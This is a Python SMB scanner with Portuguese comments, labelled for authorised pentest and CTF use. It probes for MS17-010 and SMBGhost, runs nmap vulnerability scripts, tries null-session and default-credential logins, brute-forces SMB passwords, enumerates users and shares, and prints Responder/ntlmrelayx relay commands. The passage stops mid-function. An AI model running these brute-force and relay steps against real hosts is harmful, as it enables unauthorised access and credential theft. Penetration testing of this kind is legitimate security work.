#!/usr/bin/env python3
"""
SMB Scanner - Descoberta e teste de vulnerabilidades SMB
Uso: python3 smb_scanner.py <IP> [opcoes]
"""

import sys
import socket
import struct
import subprocess
import argparse
from datetime import datetime

try:
    from impacket.smbconnection import SMBConnection
    from impacket import smb, nmb
except ImportError:
    print("[!] Impacket nao encontrado. Instale: pip install impacket")
    sys.exit(1)

# ─── Cores ────────────────────────────────────────────────────────────────────
R    = "\033[91m"
G    = "\033[92m"
Y    = "\033[93m"
B    = "\033[94m"
C    = "\033[96m"
W    = "\033[0m"
BOLD = "\033[1m"

# Mapa de dialetos SMB
DIALECTS = {
    0x00FF: "SMB1",
    0x0200: "SMB2.002",
    0x0210: "SMB2.1",
    0x0300: "SMB3.0",
    0x0302: "SMB3.0.2",
    0x0311: "SMB3.1.1",
}


def banner():
    print(f"""{C}{BOLD}
  ███████╗███╗   ███╗██████╗     ███████╗ ██████╗ █████╗ ███╗   ██╗
  ██╔════╝████╗ ████║██╔══██╗    ██╔════╝██╔════╝██╔══██╗████╗  ██║
  ███████╗██╔████╔██║██████╔╝    ███████╗██║     ███████║██╔██╗ ██║
  ╚════██║██║╚██╔╝██║██╔══██╗    ╚════██║██║     ██╔══██║██║╚██╗██║
  ███████║██║ ╚═╝ ██║██████╔╝    ███████║╚██████╗██║  ██║██║ ╚████║
  ╚══════╝╚═╝     ╚═╝╚═════╝     ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
{W}  {Y}SMB Discovery & Vulnerability Tester v2.0{W}  |  {B}Kali Linux{W}
  {Y}Uso apenas em redes autorizadas / CTF / Pentest legal{W}
""")


# ─── Portas ───────────────────────────────────────────────────────────────────

def check_port(ip, port, timeout=3):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        r = s.connect_ex((ip, port))
        s.close()
        return r == 0
    except Exception:
        return False


def check_smb_ports(ip):
    print(f"\n{B}[*] Verificando portas SMB em {ip}...{W}")
    ports = {139: "NetBIOS", 445: "SMB direto"}
    open_ports = []
    for port, name in ports.items():
        if check_port(ip, port):
            print(f"  {G}[+] Porta {port}/tcp ({name}) - ABERTA{W}")
            open_ports.append(port)
        else:
            print(f"  {R}[-] Porta {port}/tcp ({name}) - FECHADA{W}")
    return open_ports


# ─── Info SMB ─────────────────────────────────────────────────────────────────

# Mapa de build Windows → nome do SO
WIN_BUILDS = {
    # Windows XP / 2003
    "2600": "Windows XP SP3",
    "3790": "Windows Server 2003 / XP x64",
    # Windows Vista / 2008
    "6000": "Windows Vista",
    "6001": "Windows Vista SP1 / Server 2008",
    "6002": "Windows Vista SP2 / Server 2008 SP2",
    # Windows 7 / 2008 R2
    "7600": "Windows 7 / Server 2008 R2",
    "7601": "Windows 7 SP1 / Server 2008 R2 SP1",
    # Windows 8 / 2012
    "9200": "Windows 8 / Server 2012",
    "9600": "Windows 8.1 / Server 2012 R2",
    # Windows 10 / 2016+
    "10240": "Windows 10 / Server 2016 RTM",
    "14393": "Windows 10 1607 / Server 2016",
    "15063": "Windows 10 1703",
    "16299": "Windows 10 1709",
    "17134": "Windows 10 1803",
    "17763": "Windows 10 1809 / Server 2019",
    "18362": "Windows 10 1903",
    "18363": "Windows 10 1909",
    "19041": "Windows 10 2004 / 20H1",
    "19042": "Windows 10 20H2",
    "19043": "Windows 10 21H1",
    "19044": "Windows 10 21H2",
    "19045": "Windows 10 22H2",
    "19046": "Windows 10 22H2 Update",
    "20348": "Windows Server 2022",
    "22000": "Windows 11 21H2",
    "22621": "Windows 11 22H2",
    "22631": "Windows 11 23H2",
    "26100": "Windows 11 24H2",
}


def get_smb_info(ip):
    print(f"\n{B}[*] Coletando informacoes SMB...{W}")
    info = {}
    conn = None
    # Tenta 445 primeiro, depois 139 como fallback
    for port, sess_port in [(445, 445), (139, 139)]:
        try:
            conn = SMBConnection(ip, ip, timeout=7, sess_port=port)
            break
        except Exception:
            conn = None
            if port == 445:
                print(f"  {Y}[!] Timeout em 445, tentando 139...{W}")
    if conn is None:
        print(f"  {R}[-] Nao foi possivel conectar nas portas 445 e 139{W}")
        return {}
    try:

        # Tenta login vazio apenas para popular campos de negociacao
        # mesmo que falhe, alguns campos ja estarao preenchidos
        try:
            conn.login("", "")
        except Exception:
            pass

        dialect_raw  = conn.getDialect()
        dialect_name = DIALECTS.get(dialect_raw, f"Desconhecido (0x{dialect_raw:04X})")
        req          = conn.isSigningRequired()

        host   = conn.getServerName()          or ""
        dns    = conn.getServerDNSDomainName() or ""
        domain = conn.getServerDomain()        or ""
        os_raw = conn.getServerOS()            or ""

        print(f"  {G}[+] Servidor SMB respondeu{W}")
        print(f"  {C}    Host:       {host or '(nao divulgado)'}{W}")
        if dns:
            print(f"  {C}    DNS:        {dns}{W}")
        print(f"  {C}    Dominio:    {domain or '(workgroup)'}{W}")
        if os_raw:
            print(f"  {C}    SO (raw):   {os_raw}{W}")

        # Detecta build pelo OS string
        # Formatos: "Windows Server 2022 Build 20348"
        #           "Windows 7 Ultimate 7601 Service Pack 1"
        build = ""
        import re
        m = re.search(r"Build\s+(\d+)", os_raw, re.IGNORECASE)
        if not m:
            # Tenta formato Windows 7: "Windows X YYYY NNNN ..."
            m = re.search(r"\b(2600|3790|6000|6001|6002|7600|7601|9200|9600)\b", os_raw)
        if m:
            build = m.group(1)
            os_name = WIN_BUILDS.get(build, f"Windows (build {build})")
            eol_builds = {"2600","3790","6000","6001","6002","7600","7601","9200","9600"}
            eol_flag = f" {R}{BOLD}[EOL!]{W}" if build in eol_builds else ""
            print(f"  {G if build not in eol_builds else R}    SO:         {os_name} (build {build}){eol_flag}{W}")
            if build in eol_builds:
                print(f"  {R}{BOLD}    [!!!] Sistema fora de suporte - sem patches de seguranca!{W}")
        elif os_raw:
            print(f"  {C}    SO:         {os_raw}{W}")

        print(f"  {C}    Dialeto:    {dialect_name} (0x{dialect_raw:04X}){W}")

        # Dialetos suportados
        _check_dialects(ip)

        sign_color = R if not req else G
        sign_str   = "NAO obrigatorio" if not req else "Obrigatorio"
        print(f"  {sign_color}    Assinatura: {sign_str}{W}")

        info = {
            "host":             host,
            "dns":              dns,
            "domain":           domain,
            "os":               os_raw,
            "build":            build,
            "dialect":          dialect_name,
            "dialect_raw":      dialect_raw,
            "signing_required": req,
        }
    except Exception as e:
        print(f"  {Y}[!] Erro ao coletar info SMB: {e}{W}")
    finally:
        if conn:
            try:
                conn.close()
            except Exception:
                pass
    return info


def _check_dialects(ip):
    """Verifica quais dialetos SMB o servidor suporta."""
    dialects_to_test = [
        (0x00FF, "SMB 1.0"),
        (0x0200, "SMB 2.0.2"),
        (0x0210, "SMB 2.1"),
        (0x0300, "SMB 3.0"),
        (0x0311, "SMB 3.1.1"),
    ]
    supported = []
    for d_val, d_name in dialects_to_test:
        try:
            c = SMBConnection(ip, ip, timeout=3,
                              preferredDialect=d_val)
            try:
                c.login("", "")
            except Exception:
                pass
            if c.getDialect() == d_val:
                supported.append(d_name)
            c.close()
        except Exception:
            pass
    if supported:
        print(f"  {C}    Dialetos:   {', '.join(supported)}{W}")


# ─── NetBIOS ──────────────────────────────────────────────────────────────────

def netbios_query(ip):
    """Faz query NetBIOS para obter nome e grupo de trabalho."""
    print(f"\n{B}[*] Query NetBIOS (porta 137)...{W}")
    try:
        result = subprocess.run(
            ["nmblookup", "-A", ip],
            capture_output=True, text=True, timeout=10
        )
        output = result.stdout.strip()
        if output and "No reply" not in output:
            for line in output.splitlines():
                line = line.strip()
                if line and not line.startswith("Looking"):
                    print(f"  {C}    {line}{W}")
        else:
            print(f"  {Y}[!] Sem resposta NetBIOS{W}")
    except FileNotFoundError:
        # Tenta via socket UDP manualmente
        _netbios_manual(ip)
    except Exception as e:
        print(f"  {Y}[!] Erro NetBIOS: {e}{W}")


def _netbios_manual(ip):
    """Query NetBIOS manual via UDP 137."""
    try:
        pkt = (b"\x82\x28\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00"
               b"\x20\x43\x4b\x41\x41\x41\x41\x41\x41\x41\x41\x41"
               b"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
               b"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x00\x00\x21"
               b"\x00\x01")
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(3)
        s.sendto(pkt, (ip, 137))
        data, _ = s.recvfrom(1024)
        s.close()
        num_names = data[56]
        offset = 57
        for _ in range(num_names):
            name = data[offset:offset+15].decode("ascii", errors="ignore").strip()
            flags = struct.unpack(">H", data[offset+15:offset+17])[0]
            tipo = data[offset+14]
            print(f"  {C}    Nome: {name:<20} Flags: 0x{flags:04X}{W}")
            offset += 18
    except Exception:
        print(f"  {Y}[!] nmblookup nao disponivel e query manual falhou{W}")


# ─── MS17-010 via Impacket ────────────────────────────────────────────────────

def check_ms17_010_impacket(ip):
    """
    Verifica MS17-010 (EternalBlue) usando impacket diretamente.
    Envia um pacote SMB1 Trans2 SESSION_SETUP especial.
    """
    print(f"\n{B}[*] Verificando MS17-010 via impacket...{W}")
    try:
        # Conecta na porta 445 via socket raw
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((ip, 445))

        # Negociacao SMB1
        negotiate = (
            b"\x00\x00\x00\x85"           # NBT
            b"\xff\x53\x4d\x42"           # SMB header
            b"\x72\x00\x00\x00"           # negotiate protocol
            b"\x00\x18\x53\xc8"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\xff\xfe"
            b"\x00\x00\x00\x00"
            b"\x00"
            b"\x62\x00"
            b"\x02\x50\x43\x20\x4e\x45\x54\x57\x4f\x52\x4b\x20\x50\x52\x4f\x47\x52\x41\x4d\x20\x31\x2e\x30\x00"
            b"\x02\x4c\x41\x4e\x4d\x41\x4e\x31\x2e\x30\x00"
            b"\x02\x57\x69\x6e\x64\x6f\x77\x73\x20\x66\x6f\x72\x20\x57\x6f\x72\x6b\x67\x72\x6f\x75\x70\x73\x20\x33\x2e\x31\x61\x00"
            b"\x02\x4c\x4d\x31\x2e\x32\x58\x30\x30\x32\x00"
            b"\x02\x4c\x41\x4e\x4d\x41\x4e\x32\x2e\x31\x00"
            b"\x02\x4e\x54\x20\x4c\x4d\x20\x30\x2e\x31\x32\x00"
        )
        s.send(negotiate)
        s.recv(1024)

        # Session Setup / Trans2 especial para MS17-010
        setup = (
            b"\x00\x00\x00\x63"
            b"\xff\x53\x4d\x42"
            b"\x73\x00\x00\x00"
            b"\x00\x18\x07\xc0"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\xff\xfe"
            b"\x00\x00\x40\x00"
            b"\x0c"
            b"\xff\x00\x00\x00\xff\xff\x02\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00"
            b"\x4b\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x60\x48\x06\x06\x2b\x06\x01\x05"
            b"\x05\x02\xa0\x3e\x30\x3c\xa0\x0e"
            b"\x30\x0c\x06\x0a\x2b\x06\x01\x04"
            b"\x01\x82\x37\x02\x02\x0a\xa2\x2a"
            b"\x04\x28\x4e\x54\x4c\x4d\x53\x53"
            b"\x50\x00\x01\x00\x00\x00\x07\x82"
            b"\x08\xa2\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x05\x01\x28\x0a\x00\x00"
            b"\x00\x0f"
        )
        s.send(setup)
        s.recv(1024)

        # Trans2 request (trigger para MS17-010)
        trans2 = (
            b"\x00\x00\x00\x5f"
            b"\xff\x53\x4d\x42"
            b"\x32\x00\x00\x00"
            b"\x00\x18\x07\xc0"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x08\xff\xfe"
            b"\x00\x08\x01\x00"
            b"\x0f"
            b"\xff\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x56\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00"
            b"\x26\x00"
            b"\x00\x0e\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00"
            b"\x00\x56\x00\x01\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00"
        )
        s.send(trans2)
        resp = s.recv(1024)
        s.close()

        # NT_STATUS = bytes 9-12 da resposta SMB
        if len(resp) >= 13:
            status = struct.unpack("<I", resp[9:13])[0]
            # 0xC0000034 = STATUS_OBJECT_NAME_NOT_FOUND = vulneravel
            # 0x00000000 = STATUS_SUCCESS = pode estar vulneravel
            # 0xC0000022 = STATUS_ACCESS_DENIED = pode estar patchado
            if status == 0xC0000034:
                print(f"  {R}{BOLD}[!!!] MS17-010 VULNERAVEL! (STATUS_OBJECT_NAME_NOT_FOUND){W}")
                print(f"  {R}      CVE-2017-0144 / EternalBlue detectado{W}")
                return True
            elif status == 0x00000000:
                print(f"  {Y}[?] Resposta ambigua (STATUS_SUCCESS) - possivelmente vulneravel{W}")
                return None
            else:
                print(f"  {G}[-] MS17-010 nao detectado (status: 0x{status:08X}){W}")
                return False
        else:
            print(f"  {Y}[?] Resposta insuficiente do servidor{W}")
            return None

    except ConnectionRefusedError:
        print(f"  {R}[-] Porta 445 recusou conexao{W}")
        return False
    except ConnectionResetError:
        # Pode ser SMB1 desabilitado OU firewall/IDS resetando o pacote
        # Nao concluir aqui — deixar nmap NSE confirmar
        print(f"  {Y}[?] Conexao resetada no probe SMB1 - pode ser filtro de rede ou SMB1 desabilitado{W}")
        print(f"  {Y}    Verificando com nmap para confirmar...{W}")
        return None   # None = inconclusivo → triggera nmap
    except socket.timeout:
        print(f"  {Y}[?] Timeout - host pode estar filtrando SMB1{W}")
        return None
    except Exception as e:
        err = str(e)
        if "104" in err or "Connection reset" in err.lower() or "reset by peer" in err.lower():
            print(f"  {Y}[?] Reset de conexao no probe - verificando com nmap...{W}")
            return None   # None = inconclusivo → triggera nmap
        print(f"  {Y}[!] Erro: {e}{W}")
        return None


def check_smbghost(ip):
    """
    Verifica CVE-2020-0796 (SMBGhost) - SMBv3 Remote Code Execution.
    Afeta: Windows 10 1903/1909 e Windows Server 2019 v1903/1909.
    Metodo: envia SMB2 NEGOTIATE com COMPRESSION_CAPABILITIES transform.
    Se o servidor responde com suporte a compressao, pode ser vulneravel.
    """
    print(f"\n{B}[*] Verificando CVE-2020-0796 (SMBGhost - SMBv3 RCE)...{W}")

    # Primeiro tenta via nmap NSE (mais confiavel)
    result_nmap = _check_smbghost_nmap(ip)
    if result_nmap is not None:
        return result_nmap

    # Fallback: deteccao via packet crafting
    print(f"  {C}[*] Tentando deteccao manual via SMB3 compression probe...{W}")
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((ip, 445))

        # SMB2 NEGOTIATE com COMPRESSION_CAPABILITIES
        # Referencia: CVE-2020-0796 (SMBGhost) probe
        pkt = (
            b"\x00\x00\x00\xc0"                  # NBT Session
            b"\xfdSMB"                            # SMB2 Transform Header magic
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # Signature (16 bytes)
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # OriginalMessageSize + Reserved (8 bytes)
            b"\x01\x00"                            # EncryptionAlgorithm
            b"\x00\x00"                            # Flags
            b"\xfeSMB"                             # SMB2 ProtocolId
            b"\x40\x00"                            # StructureSize
            b"\x00\x00"                            # CreditCharge
            b"\x00\x00"                            # ChannelSequence
            b"\x00\x00"                            # Reserved
            b"\x00\x00"                            # Command: NEGOTIATE
            b"\x1f\x00"                            # CreditRequest
            b"\x00\x00\x00\x00"                   # Flags
            b"\x00\x00\x00\x00"                   # NextCommand
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # MessageId (8 bytes)
            b"\x00\x00\x00\x00"                   # Reserved (4 bytes)
            b"\x00\x00\x00\x00"                   # TreeId (4 bytes)
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # SessionId (8 bytes)
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # Signature (16 bytes)
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x24\x00"                            # StructureSize
            b"\x08\x00"                            # DialectCount = 8
            b"\x00\x00"                            # SecurityMode
            b"\x00\x00"                            # Reserved
            b"\x7f\x00\x00\x00"                   # Capabilities
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # ClientGuid (16 bytes)
            b"\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # NegotiateContextOffset (8 bytes)
            b"\x02\x02"                            # SMB 2.0.2
            b"\x10\x02"                            # SMB 2.1
            b"\x00\x03"                            # SMB 3.0
            b"\x02\x03"                            # SMB 3.0.2
            b"\x11\x03"                            # SMB 3.1.1
            b"\x00\x00"                            # padding
            b"\x00\x00"
            b"\x00\x00"
            b"\x06\x00"                            # COMPRESSION_CAPABILITIES context
            b"\x06\x00"                            # DataLength
            b"\x00\x00\x00\x00"                   # Reserved
            b"\x01\x00"                            # CompressionAlgorithmCount = 1
            b"\x00\x00"                            # Padding
            b"\x01\x00"                            # LZ77
        )

        s.send(pkt)
        resp = s.recv(4096)
        s.close()

        # Verifica se resposta contem COMPRESSION_CAPABILITIES (0x0006)
        if b"\x06\x00" in resp[72:] or len(resp) > 200:
            # Checar se e SMBv3.1.1 (0x0311 = bytes 68-70 na resposta)
            if len(resp) > 70:
                dialect = struct.unpack("<H", resp[68:70])[0] if len(resp) > 70 else 0
                if dialect == 0x0311:  # SMB 3.1.1 com compressao
                    print(f"  {R}{BOLD}[!!!] CVE-2020-0796 POSSIVELMENTE VULNERAVEL!{W}")
                    print(f"  {R}      Servidor SMB 3.1.1 com COMPRESSION_CAPABILITIES ativo{W}")
                    print(f"  {R}      Confirmar com: nmap -p445 --script smb-vuln-cve-2020-0796 {ip}{W}")
                    return True

        print(f"  {G}[-] Sem indicacao de compressao SMB3 vulneravel{W}")
        return False

    except ConnectionResetError:
        print(f"  {G}[-] Servidor rejeitou probe - provavelmente nao vulneravel{W}")
        return False
    except socket.timeout:
        print(f"  {Y}[?] Timeout na verificacao SMBGhost{W}")
        return None
    except Exception as e:
        print(f"  {Y}[!] Erro no probe SMBGhost: {e}{W}")
        return None


def _check_smbghost_nmap(ip):
    """Verifica CVE-2020-0796 via nmap NSE."""
    try:
        result = subprocess.run(
            ["nmap", "-p", "445", "--script", "smb-vuln-cve-2020-0796",
             "--script-timeout", "15s", "-Pn", "-T4", ip],
            capture_output=True, text=True, timeout=30
        )
        output = result.stdout
        if "VULNERABLE" in output:
            print(f"  {R}{BOLD}[!!!] CVE-2020-0796 VULNERAVEL (SMBGhost)!{W}")
            for line in output.splitlines():
                if any(k in line for k in ["VULNERABLE", "CVE", "State:", "Risk"]):
                    print(f"  {R}      {line.strip()}{W}")
            return True
        elif "NOT VULNERABLE" in output:
            print(f"  {G}[-] CVE-2020-0796 nao detectado via nmap{W}")
            return False
        else:
            # Script pode nao estar disponivel
            return None
    except Exception:
        return None


def check_ms17_010_nmap(ip):
    """Fallback: verifica MS17-010 via nmap NSE com multiplas tentativas."""
    print(f"  {B}[*] Tentando via nmap NSE como fallback...{W}")

    # Tentativa 1: porta 445, modo padrao
    attempts = [
        (["nmap", "-p", "445", "--script", "smb-vuln-ms17-010",
          "--script-timeout", "20s", "-Pn", "-T4", ip], 40),
        # Tentativa 2: porta 139 (NetBIOS), forcando SMB1
        (["nmap", "-p", "139", "--script", "smb-vuln-ms17-010",
          "--script-timeout", "20s", "-Pn", "-T3", ip], 40),
        # Tentativa 3: ambas portas com script args para SMB1
        (["nmap", "-p", "139,445", "--script", "smb-vuln-ms17-010",
          "--script-args", "smbdomain=,smbuser=,smbpass=",
          "--script-timeout", "20s", "-Pn", ip], 45),
    ]

    for cmd, timeout in attempts:
        try:
            result = subprocess.run(cmd, capture_output=True, text=True,
                                    timeout=timeout)
            output = result.stdout
            if "VULNERABLE" in output:
                print(f"  {R}{BOLD}[!!!] MS17-010 VULNERAVEL via nmap!{W}")
                for line in output.splitlines():
                    if any(k in line for k in ["VULNERABLE", "State:", "Risk", "CVE"]):
                        print(f"  {R}      {line.strip()}{W}")
                return True
            elif "NOT VULNERABLE" in output:
                print(f"  {G}[-] nmap: MS17-010 nao detectado{W}")
                return False
            # else: inconclusivo, tenta proximo
        except subprocess.TimeoutExpired:
            pass
        except Exception:
            pass

    print(f"  {Y}[?] nmap: resultado inconclusivo em todas as tentativas{W}")
    return None


# ─── Outros scripts NSE ───────────────────────────────────────────────────────

def check_smb_relay(ip, signing_required):
    """
    SMB Relay: se signing nao e obrigatorio, hashes NTLM capturados
    podem ser retransmitidos para autenticar no alvo.
    """
    print(f"\n{B}[*] Verificando SMB Relay (NTLM Relay)...{W}")
    if not signing_required:
        print(f"  {R}{BOLD}[!!!] SMB RELAY POSSIVEL!{W}")
        print(f"  {R}      Assinatura SMB nao obrigatoria - alvo aceita relay de hashes NTLM{W}")
        print(f"  {Y}      Para explorar: capture hashes com Responder e retransmita com ntlmrelayx{W}")
        print(f"  {Y}      Responder:     responder -I eth0 -rdw{W}")
        print(f"  {Y}      NTLMRelayx:    impacket-ntlmrelayx -t smb://{ip} -smb2support{W}")
        return True
    else:
        print(f"  {G}[-] Assinatura SMB obrigatoria - relay bloqueado{W}")
        return False


def check_smb_vulns_nmap(ip):
    print(f"\n{B}[*] Verificando outras vulnerabilidades SMB via nmap...{W}")
    scripts = [
        "smb-vuln-ms08-067",
        "smb-vuln-ms06-025",
        "smb-vuln-ms07-029",
        "smb-vuln-ms10-054",
        "smb-vuln-ms10-061",
        "smb-security-mode",
        "smb2-security-mode",
        "smb-enum-domains",
    ]
    try:
        result = subprocess.run(
            ["nmap", "-p", "139,445", f"--script={','.join(scripts)}",
             "--script-timeout", "10s", "-Pn", "-T4", ip],
            capture_output=True, text=True, timeout=60
        )
        output = result.stdout
        found = False
        for line in output.splitlines():
            if "VULNERABLE" in line:
                print(f"  {R}{line.strip()}{W}")
                found = True
            elif any(k in line for k in ["message signing", "WARNING", "disabled"]):
                print(f"  {Y}{line.strip()}{W}")
                found = True
            elif "|" in line and any(k in line for k in ["State:", "CVE", "smb2", "smb-"]):
                print(f"  {C}{line.strip()}{W}")
        if not found:
            print(f"  {G}[-] Nenhuma vulnerabilidade adicional detectada{W}")
    except Exception as e:
        print(f"  {Y}[!] Erro: {e}{W}")


# ─── Acesso anonimo ───────────────────────────────────────────────────────────

def try_anonymous_login(ip):
    print(f"\n{B}[*] Tentando acesso anonimo / null session...{W}")
    credentials = [
        ("",          "",          "Null session"),
        ("anonymous", "",          "anonymous (sem senha)"),
        ("anonymous", "anonymous", "anonymous/anonymous"),
        ("guest",     "",          "guest (sem senha)"),
        ("guest",     "guest",     "guest/guest"),
    ]
    for user, passwd, desc in credentials:
        try:
            conn = SMBConnection(ip, ip, timeout=5)
            conn.login(user, passwd)
            print(f"  {G}[+] ACESSO OBTIDO com '{desc}'{W}")
            print(f"      Usuario: '{user}' | Senha: '{passwd}'")
            return conn, user, passwd
        except Exception as e:
            err = str(e)
            if "STATUS_LOGON_FAILURE" in err or "STATUS_ACCESS_DENIED" in err:
                print(f"  {R}[-] Falhou: '{desc}'{W}")
            elif "STATUS_ACCOUNT_DISABLED" in err:
                print(f"  {Y}[-] Conta desabilitada: '{desc}'{W}")
            elif "STATUS_BAD_NETWORK_NAME" in err:
                print(f"  {Y}[-] Rede invalida: '{desc}'{W}")
            else:
                print(f"  {Y}[-] Erro ({desc}): {err[:70]}{W}")
    return None, None, None


# ─── Brute force com wordlist ─────────────────────────────────────────────────

COMMON_CREDS = [
    ("administrator", ""),
    ("administrator", "administrator"),
    ("administrator", "password"),
    ("administrator", "Password1"),
    ("administrator", "admin"),
    ("administrator", "123456"),
    ("admin",         ""),
    ("admin",         "admin"),
    ("admin",         "password"),
    ("admin",         "admin123"),
    ("user",          "user"),
    ("user",          "password"),
    ("root",          ""),
    ("root",          "root"),
    ("root",          "toor"),
    ("samba",         "samba"),
    ("test",          "test"),
    ("demo",          "demo"),
]


def load_wordlist(path):
    """Carrega wordlist de arquivo, uma entrada por linha."""
    try:
        with open(path) as f:
            return [line.strip() for line in f if line.strip()]
    except Exception as e:
        print(f"  {Y}[!] Nao foi possivel carregar {path}: {e}{W}")
        return []


def brute_force(ip, userlist=None, passlist=None):
    """Testa credenciais comuns + wordlists opcionais."""
    print(f"\n{B}[*] Brute force com credenciais comuns...{W}")
    creds = list(COMMON_CREDS)

    # Adiciona combinacoes das wordlists
    if userlist and passlist:
        print(f"  {C}[*] Wordlist: {len(userlist)} usuarios x {len(passlist)} senhas = {len(userlist)*len(passlist)} combinacoes{W}")
        for u in userlist:
            for p in passlist:
                creds.append((u, p))
    elif userlist:
        for u in userlist:
            for _, p in COMMON_CREDS:
                creds.append((u, p))
    elif passlist:
        for u, _ in COMMON_CREDS:
            for p in passlist:
                creds.append((u, p))

    found = []
    print(f"  {C}[*] Testando {len(creds)} combinacoes...{W}")
    for user, passwd in creds:
        try:
            conn = SMBConnection(ip, ip, timeout=4)
            conn.login(user, passwd)
            print(f"  {R}{BOLD}[!!!] CREDENCIAL VALIDA: {user}:{passwd}{W}")
            found.append((conn, user, passwd))
            # Nao fecha - retorna a conexao
            break
        except Exception as e:
            err = str(e)
            if "STATUS_LOGON_FAILURE" in err:
                pass   # credencial invalida, silencioso
            elif "STATUS_ACCOUNT_DISABLED" in err:
                print(f"  {Y}    Conta desabilitada: {user}{W}")
            elif "STATUS_ACCOUNT_LOCKED_OUT" in err:
                print(f"  {R}    Conta bloqueada: {user} - parando brute force!{W}")
                break
            elif "STATUS_PASSWORD_MUST_CHANGE" in err:
                print(f"  {Y}[+] Senha expirada (credencial valida!): {user}:{passwd}{W}")
                found.append((None, user, passwd))
            else:
                pass   # outros erros, ignora

    if not found:
        print(f"  {R}[-] Nenhuma credencial comum funcionou{W}")
        return None, None, None

    conn, user, passwd = found[0]
    return conn, user, passwd


# ─── Enumeracao de usuarios via RPC ──────────────────────────────────────────

def enum_users_rpc(ip, user="", passwd=""):
    """Enumera usuarios via rpcclient."""
    print(f"\n{B}[*] Enumerando usuarios via RPC...{W}")
    try:
        # Tenta null session
        cred_arg = f"{user}%{passwd}" if user else "%"
        result = subprocess.run(
            ["rpcclient", "-U", cred_arg, "-N", ip,
             "-c", "enumdomusers"],
            capture_output=True, text=True, timeout=10
        )
        output = result.stdout.strip()
        if output and "user:" in output:
            print(f"  {G}[+] Usuarios encontrados:{W}")
            for line in output.splitlines():
                if "user:" in line:
                    print(f"  {C}    {line.strip()}{W}")
        elif "NT_STATUS_ACCESS_DENIED" in result.stderr:
            print(f"  {R}[-] Acesso negado ao RPC{W}")
        else:
            print(f"  {Y}[-] Sem usuarios via RPC (null session bloqueada){W}")

        # Tenta tambem enumerar grupos
        result2 = subprocess.run(
            ["rpcclient", "-U", cred_arg, "-N", ip,
             "-c", "enumdomgroups"],
            capture_output=True, text=True, timeout=10
        )
        if result2.stdout and "group:" in result2.stdout:
            print(f"  {G}[+] Grupos encontrados:{W}")
            for line in result2.stdout.splitlines():
                if "group:" in line:
                    print(f"  {C}    {line.strip()}{W}")
    except FileNotFoundError:
        print(f"  {Y}[!] rpcclient nao encontrado{W}")
    except Exception as e:
        print(f"  {Y}[!] Erro RPC: {e}{W}")


# ─── Shares e arquivos ────────────────────────────────────────────────────────

COMMON_SHARES = [
    "C$", "D$", "E$", "ADMIN$", "IPC$",
    "Users", "Public", "Shares", "Data", "Backup",
    "Documents", "Files", "Transfer", "Upload",
    "wwwroot", "inetpub", "ftp", "web",
    "print$", "NETLOGON", "SYSVOL",
]


def list_shares(conn, ip):
    print(f"\n{B}[*] Listando compartilhamentos...{W}")
    shares_info = []
    type_names = {0: "Disco", 1: "Impressora", 2: "Dispositivo", 3: "IPC",
                  2147483648: "Disco oculto", 2147483649: "Impressora oculta"}
    try:
        shares = conn.listShares()
        for share in shares:
            name   = share['shi1_netname'][:-1]
            stype  = share['shi1_type']
            remark = (share['shi1_remark'][:-1]
                      if share['shi1_remark'] else "")
            tipo = type_names.get(stype, f"Tipo {stype}")
            shares_info.append((name, tipo, remark))
            hidden = name.endswith("$")
            icon = f"{Y}$" if hidden else f"{G}+"
            print(f"  [{icon}{W}] {name:<20} [{C}{tipo}{W}] {remark}")
        return shares_info
    except Exception as e:
        err = str(e)
        if "ACCESS_DENIED" in err or "0xc0000022" in err:
            print(f"  {Y}[!] listShares negado - tentando shares por nome direto...{W}")
            return _brute_shares(conn)
        print(f"  {R}[-] Erro ao listar shares: {e}{W}")
        return []


def _brute_shares(conn):
    """Tenta acessar shares por nome quando listShares e negado."""
    found = []
    for name in COMMON_SHARES:
        try:
            conn.listPath(name, "\\*")
            tipo = "IPC" if name == "IPC$" else ("Disco oculto" if name.endswith("$") else "Disco")
            found.append((name, tipo, ""))
            icon = f"{Y}$" if name.endswith("$") else f"{G}+"
            print(f"  [{icon}{W}] {name:<20} [{C}{tipo}{W}] (acesso confirmado)")
        except Exception as e:
            err = str(e)
            if "ACCESS_DENIED" in err or "0xc0000022" in err:
                print(f"  {R}[-] {name:<20} acesso negado{W}")
            elif "BAD_NETWORK_NAME" in err or "0xc00000cc" in err:
                pass   # share nao existe, silencioso
            elif "OBJECT_NAME_NOT_FOUND" in err:
                pass
            else:
